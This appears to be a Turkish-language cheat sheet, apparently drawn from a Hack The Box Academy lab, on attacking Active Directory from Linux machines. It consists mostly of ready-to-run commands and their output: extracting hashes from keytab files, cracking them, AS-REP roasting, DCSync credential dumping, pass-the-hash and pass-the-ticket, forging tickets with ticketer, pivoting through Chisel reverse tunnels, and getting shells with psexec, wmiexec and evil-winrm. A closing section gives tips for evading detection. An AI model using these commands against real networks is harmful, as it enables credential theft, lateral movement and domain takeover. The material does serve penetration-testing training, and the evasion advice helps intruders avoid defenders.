## Gerekli Araçlar

```bash
# Impacket Suite (Temel araçlar)
sudo apt install impacket-scripts

# Kerbrute (Keşif için)
go install github.com/ropnop/kerbrute@latest

# CrackMapExec (Test için)
pip install crackmapexec
```

## Ortam Keşfi (Environment Scouting & Enumeration)

```bash
# Kullanıcıya bağlanma
ssh david@inlanefreight.htb@10.129.204.23 -p 2222

# Active Directory ortamında Linux makinelerinin kimlik bilgilerini içeren dosya
klist -k /etc/krb5.keytab
kinit -k -t /etc/krb5.keytab <USER>$
klist
smbclient //DC01/linux01 -k
```

Linikatz çıktısı örnek dosya adları:
- `_etc_krb5.keytab.29352`
- `_etc_krb5.conf.24895`

```bash
# Domain bilgisi çekme
python3 /usr/share/doc/python3-impacket/examples/GetADUsers.py -all -dc-ip 10.10.10.10 DOMAIN.LOCAL
# veya
realm list # Domain bilgisi
# veya
ps -ef | grep -i "winbind\|sssd"

# Keytab dosyalarını bulma
find / -name *keytab* -ls 2>/dev/null
# veya
python3 /opt/keytabextract.py /opt/specialfiles/carlos.keytab

# CCACHE dosyalarını bulma
env | grep -i krb5
ls -la /tmp

# Kimlik bilgisi materyalini listeleme (Dump Credential Material)
klist -k -t /opt/specialfiles/carlos.keytab
```

Örnek çıktı:

```text
Keytab name: FILE:/opt/specialfiles/carlos.keytab
KVNO Timestamp           Principal
---- ------------------- ------------------------------------------------------
   1 01/20/2026 17:25:01 carlos@INLANEFREIGHT.HTB
   1 01/20/2026 17:25:01 carlos@INLANEFREIGHT.HTB
   1 01/20/2026 17:25:01 carlos@INLANEFREIGHT.HTB
```

```bash
# Keytab ile TGT alıp CCACHE'e yazma
kinit carlos@INLANEFREIGHT.HTB -k -t /opt/specialfiles/carlos.keytab
klist
```

Örnek çıktı:

```text
Ticket cache: FILE:/tmp/krb5cc_647401107_FzYTA8
Default principal: carlos@INLANEFREIGHT.HTB

Valid starting       Expires              Service principal
01/20/2026 17:27:20  01/21/2026 03:27:20  krbtgt/INLANEFREIGHT.HTB@INLANEFREIGHT.HTB
        renew until 01/21/2026 17:27:19
01/20/2026 17:34:13  01/21/2026 03:27:20  cifs/dc01@INLANEFREIGHT.HTB ( SMB )
01/20/2026 17:34:41  01/21/2026 03:27:20  HTTP/dc01@INLANEFREIGHT.HTB ( WINRM )
        renew until 01/21/2026 17:27:19
```

```bash
echo $KRB5CCNAME # CCACHE kontrolü
export KRB5CCNAME=/tmp/krb5cc_647401107_FzYTA8 # Tanımlı değilse elle belirleme

python3 /opt/keytabextract.py /opt/specialfiles/carlos.keytab
```

Örnek çıktı:

```text
[*] RC4-HMAC Encryption detected. Will attempt to extract NTLM hash.
[*] AES256-CTS-HMAC-SHA1 key found. Will attempt hash extraction.
[*] AES128-CTS-HMAC-SHA1 hash discovered. Will attempt hash extraction.
[+] Keytab File successfully imported.
        REALM : INLANEFREIGHT.HTB
        SERVICE PRINCIPAL : carlos/
        NTLM HASH : a738f92b3c08b424ec2d99589a9cce60
        AES-256 HASH : 42ff0baa586963d9010584eb9590595e8cd47c489e25e82aae69b1de2943007f
        AES-128 HASH : fa74d5abf4061baa1d4ff8485d1261c4
```

```bash
hashcat -m 1000 a738f92b3c08b424ec2d99589a9cce60 /usr/share/wordlists/rockyou.txt
smbclient -L //dc01/ -k -no-pass
smbclient //dc01/carlos$ -k -no-pass

impacket-wmiexec inlanefreight.htb/carlos@dc01 -k -no-pass
evil-winrm -i dc01 -r INLANEFREIGHT.HTB

# Kerberos AS-REP Roasting (Zayıf parolalar)
python3 /usr/share/doc/python3-impacket/examples/GetNPUsers.py DOMAIN.LOCAL/ -usersfile users.txt -format hashcat -outputfile asrep_hashes.txt -dc-ip 10.10.10.10

# Kerbrute ile kullanıcı/servis keşfi
kerbrute userenum -d DOMAIN.LOCAL --dc 10.10.10.10 usernames.txt
```

## Keytab ve CCACHE İstismarı

## DCSync Saldırısı (En Etkili)

```bash
# Domain Admin veya DCSync yetkisi gereklidir
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py -dc-ip 10.10.10.10 DOMAIN.LOCAL/administrator:'Password123' -just-dc

# Veya hash ile
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py -hashes :aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 DOMAIN.LOCAL/administrator@10.10.10.10
```

## Overpass-the-Hash (PTH)

```bash
# NTLM hash üzerinden TGT bileti oluşturma
python3 /usr/share/doc/python3-impacket/examples/GetTGT.py -hashes :aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 DOMAIN.LOCAL/administrator

# Bilet otomatik olarak kaydedilir: /tmp/krb5cc_500
export KRB5CCNAME=/tmp/krb5cc_500
```

## Proxychains ile Pass-the-Ticket

```bash
wget https://github.com/jpillora/chisel/releases/download/v1.7.7/chisel_1.7.7_linux_amd64.gz
gzip -d chisel_1.7.7_linux_amd64.gz
mv chisel_* chisel && chmod +x ./chisel
sudo ./chisel server --reverse

xfreerdp /v:10.129.204.23 /u:david /d:inlanefreight.htb /p:Password2 /dynamic-resolution
```

```cmd
c:\tools\chisel.exe client 10.10.14.33:8080 R:socks
```

```bash
export KRB5CCNAME=/home/htb-student/krb5cc_647401106_I8I133

# Impacket
proxychains impacket-wmiexec dc01 -k
impacket-ticketConverter krb5cc_647401106_I8I133 julio.kirbi

# Evil-WinRM
sudo apt-get install krb5-user -y
proxychains evil-winrm -i dc01 -r inlanefreight.htb
```

### Chisel Tüneli Kurma (Pivot)

```bash
# Saldırgan makinede (8080 portu açık olmalıdır)
./chisel server -p 8080 --reverse

# Ele geçirilen dahili makinede (DC'ye erişimi olan)
./chisel client 10.10.10.100:8080 R:1080:127.0.0.1:80
# Bu komut, yerel 1080 portundan DC trafiğini yönlendirir
```

### Proxychains Yapılandırması

```text
# /etc/proxychains.conf
socks5 127.0.0.1 1080
```

### `/etc/hosts` Düzenleme (Sabit IP Eşleme)

```bash
# Domain adlarını IP adreslerine eşle
echo "10.10.10.10 dc01.domain.local" >> /etc/hosts
echo "10.10.10.10 domain.local" >> /etc/hosts
echo "10.10.10.11 srv01.domain.local" >> /etc/hosts
```

### Kerberos Yapılandırması (`/etc/krb5.conf`)

```bash
cat > /etc/krb5.conf << EOF
[libdefaults]
    default_realm = DOMAIN.LOCAL
    dns_lookup_realm = false
    dns_lookup_kdc = false
    rdns = false

[realms]
    DOMAIN.LOCAL = {
        kdc = dc01.domain.local
        admin_server = dc01.domain.local
    }
EOF
```

### Tünel ve Proxychains Testi

```bash
# Chisel tüneli aktif mi? Test et
proxychains nmap -p 88,445 10.10.10.10

# DNS atlatma (bypass) testi
proxychains nslookup dc01.domain.local 127.0.0.1
# /etc/hosts dosyasından yanıt gelmelidir
```

### Kimlik Bilgisi / Hash Elde Etme

```bash
# Proxy üzerinden TGT alma
proxychains python3 GetTGT.py -hashes :NTLMHASH domain.local/administrator

# Veya AS-REP Roasting
proxychains python3 GetNPUsers.py domain.local/ -usersfile users.txt -no-pass -dc-ip 10.10.10.10
```

### TGT Bileti Oluşturma

```bash
# PTH → TGT (Proxy üzerinden)
proxychains python3 /usr/share/doc/python3-impacket/examples/GetTGT.py \
  -hashes :aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 \
  domain.local/administrator

# Bilet /tmp/krb5cc_500 konumunda oluşturulacaktır
export KRB5CCNAME=/tmp/krb5cc_admin
klist  # Doğrula
```

### Proxy Üzerinden Pass-the-Ticket Saldırıları

```bash
# SMB Erişimi
proxychains impacket-smbclient //dc01.domain.local/C$ -k -no-pass

# PSEXEC
proxychains impacket-psexec domain.local/administrator@dc01.domain.local/ -k -no-pass

# WMIEXEC (Gizli / Stealth)
proxychains impacket-wmiexec domain.local/administrator@10.10.10.11 -k -no-pass "whoami /all"

# RPCDUMP (Hash dökümü)
proxychains impacket-rpcdump domain.local/administrator@dc01.domain.local -k -no-pass
```

## Linikatz

```bash
wget https://raw.githubusercontent.com/CiscoCXSecurity/linikatz/master/linikatz.sh
./linikatz.sh
```

## AS-REP Roasting Sonrası

```bash
# Kırılan parola ile TGT alma
python3 /usr/share/doc/python3-impacket/examples/GetTGT.py DOMAIN.LOCAL/user -dc-ip 10.10.10.10
```

## Bilet (Ticket) Yönetimi

```bash
# Mevcut biletleri görüntüleme
export KRB5CCNAME=FILE:/tmp/tickets
klist

# Bilet dışa aktarma (.kirbi formatı)
python3 /usr/share/doc/python3-impacket/examples/ticketer.py -nthash 31d6cfe0d16ae931b73c59d7e0c089c0 -domain-sid S-1-5-21-xxx -domain DOMAIN.LOCAL administrator -user-id 500

# Biletleri kopyalama
scp /tmp/admin.ccache user@linux-server:/tmp/
```

## SMB Erişimi

```bash
# SMB paylaşımlarına erişme
export KRB5CCNAME=/tmp/krb5cc_admin
impacket-smbclient //10.10.10.10/C$ -k -no-pass

# PSEXEC ile shell alma
impacket-psexec DOMAIN.LOCAL/administrator@10.10.10.10 -k -no-pass
```

## WinRM Erişimi

```bash
impacket-wmiexec DOMAIN.LOCAL/administrator@10.10.10.10 -k -no-pass
impacket-rpcdump DOMAIN.LOCAL/administrator@10.10.10.10 -k -no-pass
```

## Servis Erişimi

```bash
# MSSQL
impacket-mssqlclient DOMAIN.LOCAL/administrator@10.10.10.10 -k -no-pass

# RDP (xfreerdp ile)
xfreerdp /u:DOMAIN.LOCAL\\administrator /v:10.10.10.10 /cert:ignore
```

## Tespit ve Atlatma (Detection & Evasion)

- **Event ID 4769:** Kerberos Servis Bileti İşlemleri (Kerberos Service Ticket Operations)
- **Event ID 4624:** Oturum Açma Türü 9 — NewCredential (Logon Type 9)
- Linux makinelerinden gelen olağan dışı servis oturum açma işlemleri

```bash
# Bilet ömrünü kısaltma (30 dakika)
python3 /usr/share/doc/python3-impacket/examples/ticketer.py -nthash HASH -domain-sid SID -domain DOMAIN.LOCAL user -user-id 500 -duration 30m

# OPSEC dostu zamanlama
sleep $((RANDOM % 300)); impacket-psexec ...

# Kerberos yapılandırmasının doğru olduğundan emin olma
cat /etc/krb5.conf
```

Örnek `/etc/krb5.conf`:

```ini
[libdefaults]
    default_realm = DOMAIN.LOCAL
    dns_lookup_realm = false
    dns_lookup_kdc = false
```

```bash
kinit -k -t /tmp/admin.keytab administrator@DOMAIN.LOCAL
```

